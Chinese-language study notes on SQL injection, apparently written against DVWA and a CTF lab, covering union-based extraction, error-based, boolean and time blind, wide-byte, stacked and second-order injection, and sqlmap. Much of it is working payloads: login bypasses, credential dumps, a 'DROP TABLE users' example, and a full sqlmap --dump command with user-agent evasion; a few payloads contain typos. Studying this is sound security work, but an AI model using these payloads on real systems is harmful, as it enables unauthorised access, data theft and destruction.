---
title: "SQL注入"
description: "成因、整型与字符型两类注入的判断方法、联合查询取数链路，以及报错、布尔、时间盲注和宽字节、堆叠、二次注入、sqlmap 用法。"
pubDate: 2026-12-06
category: xuexi-biji
tags: ["SQL注入", "sqlmap", "报错注入", "盲注"]
draft: false
---

## 产生原因

开发者未对用户的输入做严格的过滤与校验，攻击者将恶意的sql代码写进输入框，导致数据库将恶意代码当作正常的sql语句执行。

## 理论基础
### kali中连接数据库:

```
sudo service mysql start #开启mysql服务

sudo mysql -u root  #连接数据库
```

![图 1](/images/sql-zhuru/img-01.webp)

### 基础语句:

```
show databases;  #查看所有数据库
use 数据库名; #使用数据库
select database(); #查看当前数据库
show tables; #查看所有表
desc 表名;  #查看表结构
SELECT VERSION(); #查看版本号
```

### 查询语句: 

```
1.查询所有字段:select * from users;
2.查询指定字段:select user,password from users;
3.条件查询:select * from users where user='admin'
4.逻辑与：select * from users where user='admin' and user_id=1;
5.逻辑或: select * from users where user='admin' or user_id=1;
```

### 联合查询

```
字段数必须相同:

SELECT 1, 2 FROM employees UNION SELECT 1,2 FROM managers;
```

### 特殊库 :
```
show databases
等同于:
select distinct table_schema from information_schema.tables;

```

```
show tables
等同于:
select table_name from information_schema.tables where table_schema='dvwa';
```

![图 2](/images/sql-zhuru/img-02.webp)

## SQL注入的两大类
### 整型

1、参数是数字 int 类型（id、page、age 等）  
2、SQL 中不需要单引号包裹
```
 1  -- 正常请求（查看 id=1 的商品）
 2  /product?id=1
 3  -- SQL: SELECT * FROM products WHERE id = 1
 4  
 5  -- 攻击 1：查看所有商品
 6  /product?id=1 OR 1=1
 7  -- SQL: SELECT * FROM products WHERE id = 1 OR 1=1
 8  
 9  -- 攻击 2：联合查询获取其他表数据
10  /product?id=-1 UNION SELECT username, password FROM users
11  -- SQL: SELECT * FROM products WHERE id = -1 UNION SELECT
    username, password FROM users
12  
13  -- 攻击 3：注释掉后续条件
14  /product?id=1; DROP TABLE users --
15  -- SQL: SELECT * FROM products WHERE id = 1; DROP TABLE
    users --
```


### 字符型
1、参数是字符串类型（username、search、email 等）  
2、SQL 中需要单引号包裹  
3、必须闭合单引号才能注入

```
 1  -- 登录场景（最经典案例）
 2  原始 SQL:
 3  SELECT * FROM users WHERE username = '$user' AND password =
 4  '$pass'
 5  
 6  -- 攻击 1：万能密码登录
 7  用户名：admin' --
 8  密码：任意
 9  最终 SQL:
10  SELECT * FROM users WHERE username = 'admin' -- ' AND
11  password = '任意'
12  结果：无需密码登录 admin 账户
13  
14  -- 攻击 2：联合查询
15  用户名：' UNION SELECT 1,2,version() --
16  密码：任意
17  最终 SQL:
18  SELECT * FROM users WHERE username = '' UNION SELECT
19  1,2,version() -- ' AND password = '任意'
20  
21  -- 攻击 3：报错注入获取信息
22  用户名：' AND updatexml(1,concat(0x7e, (SELECT
23  @@version),0x7e),1) --
24  结果：通过错误信息获取数据库版本
```

## 两大类型的判断方法

如果是字符型：
```
输入一个单引号报错、两个单引号正常、三个单引号报错、四个单引号正常。
```

## 恒真式注入

```
'or 1=1#
admin'# 万能密码登录
```

```
select * from users where username='$input';

输入:
'or 1=1#

变成:
SELECT * FROM users WHERE username='' or 1=1#';
```
## 联合查询

### 查询字段数
```
1' order by 1 # -- 正常，按第1列排序
1' order by 2 # -- 正常，按第2列排序
1' order by 3 # -- 正常，按第3列排序
1' order by 4 # -- 报错（因为只有3列），说明字段数为 3
```

### mySQL数据库查询版本号与库名
```
'1 union select 1,2,3#  --找回显点
'1 unoion select 1,version(),database()# --假设回显点是2,3
```

### 获取数据库

```
' union select database(),2#

' union select schema_name,2 from information_schema.schemata#
```

### 获取表
```
' union select table_name,2 from information_schema.tables where table_schema=database()#
```

### 获取列
```
' union select colum_name,2 from information_schema.columns where table_name='users'#
```

## 获取数据

```
' union select user,password from users#
```

### 获取多列数据 --concat

```
select user,concat('password:',password,' user_id:',user_id) from dvwa.users;
```

## 报错注入
故意让数据库报错，在报错的回显中输出需要的信息
实战中记住模板即可：
```
最常用 updatexml:
?id=1 AND updatexml(1,concat(0x7e,version(),0x7e),1) --+

extractvalue:
?id=1 AND extractvalue(1,concat(0x7e,version())) --+

exp() 数学函数溢出报错：
?id=1 AND EXP(~(SELECT * FROM (SELECT version()) x)) --+

```

## 布尔盲注
一般手工的话可以使用二分法，但是效率太低了，可以写脚本或者bp直接爆破

```
?id = 1 and ascii(substr(database(),1,1))=64;
```

## 时间盲注
和布尔盲注同理，手工的话可以使用二分法，但是效率太低了，可以写脚本或者bp直接爆破

```
?id=1 and if(ascii(substr(查询语句, 查第几位, 1)) = 猜测的ascii值, sleep(3), 1)
```

## 宽字节注入

原理：利用GBK等编码特性，使得转义字符反斜杠 `\`（URL 编码 `%5c`）失效，让之前被转义的 ' 逃逸

**攻击者输入 `%df%27`** → **程序转义后变为 `%df%5c%27`** → **数据库以 GBK 解析，将 `%df%5c` 识别为一个汉字（如“運”）** → **最终留下一个“裸”的单引号 `'`，成功逃逸**。

一旦单引号成功逃逸，后续的注入手法就与常规 SQL 注入无异。
```
-1%df' union select 1, database(), 3, 4  %23
```

## 堆叠注入

在mysql中，正常情况可以通过分号;来拼接执行一次性多个sql语句。
堆叠注入造成的函数`mysql_multi_query()`可同时执行多个语句，只要权限够，可以实现增删改查。但是PHP为了防止sql注入机制，往往使用调用数据库的函数是`mysqli_query()`函数，其只能执行一条语句，分号后面的内容将不会被执行，堆叠注入的使用条件十分有限，但是一旦能够被使用，将可能对网站造成十分大的威胁。


## 二次注入

二次注入的原理，在第一次进行数据库插入数据的时候，使用了addslashes、get_magic_quotes_gpC、mysql_escape_string、mysq_real_escape_string等函数对其中的特殊字符进行了转义，但是addslashes有一个特点就是虽然参数在过滤后会添加“”进行转义，但是“”并不会插入到数据库中，在写入数据库的时候还是保留了原来的数据。在将数据存入到了数据库中后，开发者就认为数据是可信的。在下一次进行需要进行查询的时候，直接从数据库中取出了脏数据，没有进行进一步的检验和处理，这样就会造成SQL的二次注入。


## sqlmap的用法


```
扫描参数:
-u:扫描的目标url
--batch:自动处理提示信息
--cookie: 附加cookie参数
```

```
获取数据参数:
功能              sqlmap 参数                   说明
 
获取数据库名       `--dbs`                     枚举所有数据库
获取当前数据库     `--current-db`              查看当前使用的数据库
获取表名          `--tables`                  举指定数据库中的表
获取列名          `--columns`                 枚举指定表中的字段
获取数据          `--dump`                    导出指定表的数据
获取全部数据       `--dump-all`                尝试导出所有数据库的数
```

```
-no-cast:关闭sqlmap默认的数据类型转换机制。
-fresh-queries:忽略之前缓存的查询结果，重新获取数据。
```

```
--random-agent --绕过UA检测
```

```
sqlmap --batch -u "http://ebe01e55326c231ec6e05626.http-ctf2.dasctf.com/check.php?username=1&password=1" --random-agent -D geek -T l0ve1ysq1 -C 'id,password,username' --dump
```


![图 3](/images/sql-zhuru/img-03.webp)



